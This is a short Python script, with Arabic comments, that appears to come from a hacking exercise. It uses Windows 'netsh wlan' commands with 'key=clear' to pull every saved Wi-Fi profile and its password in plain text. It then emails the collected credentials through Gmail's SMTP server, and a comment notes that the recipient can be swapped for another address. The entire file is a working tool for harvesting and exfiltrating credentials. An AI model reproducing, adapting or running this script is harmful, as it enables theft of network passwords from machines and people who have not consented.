import subprocess
import smtplib
import re
import getpass  # تم إضافة هذا السطر المهم

# 1. الحصول على البريد الإلكتروني وكلمة المرور من المستخدم
print("[+] Starting WiFi profile extraction...")   #ليعرف المستخدم أن البرنامج بدأ العمل.


email = input("Enter your email: ")
password = getpass.getpass("Enter your email password: ")  # getpass تخفي الأحرف عند الكتابة

# 2. دالة إرسال البريد الإلكتروني
def send_mail(email, password, message):
    server = smtplib.SMTP("smtp.gmail.com", 587)
    server.starttls()
    server.login(email, password)
    # إرسال البريد إلى نفس المستخدم (يمكنك تغيير العنوان الثاني إلى بريد آخر)
    server.sendmail(email, email, message)
    server.quit()
    print("\n[+] Email sent successfully.") # رسالة التأكيد

# 3. تنفيذ أوامر جمع بيانات الواي فاي
print("\n[+] Gathering Wi-Fi profiles...")
command = "netsh wlan show profile"
networks = subprocess.check_output(command, shell=True, text=True) # text=True يعطينا نصاً مباشرة

# البحث عن أسماء الشبكات
network_names_list = re.findall(r"Profile\s*:\s(.*)", networks)

result_text = "" # متغير نصي لجمع النتائج

for network_name in network_names_list:
    network_name = network_name.strip() # إزالة المسافات الزائدة
    command = f'netsh wlan show profile "{network_name}" key=clear' # استخدام f-string أسهل
    try:
        current_result = subprocess.check_output(command, shell=True, text=True)
        result_text += current_result
        result_text += "\n" + "-"*50 + "\n" # فاصل بين نتائج كل شبكة
    except subprocess.CalledProcessError:
        # في حال حدوث خطأ مع شبكة معينة (مثلاً ليس لها ملف تعريف)
        result_text += f"Could not retrieve details for: {network_name}\n"
        result_text += "-"*50 + "\n"

# 4. بعد الانتهاء من الجمع، يتم إرسال النتائج عبر البريد الإلكتروني
print("\n[+] Sending gathered data via email...")
if result_text: # التأكد من وجود محتوى للإرسال
    send_mail(email, password, result_text)
else:
    print("[-] No data was gathered to send.")
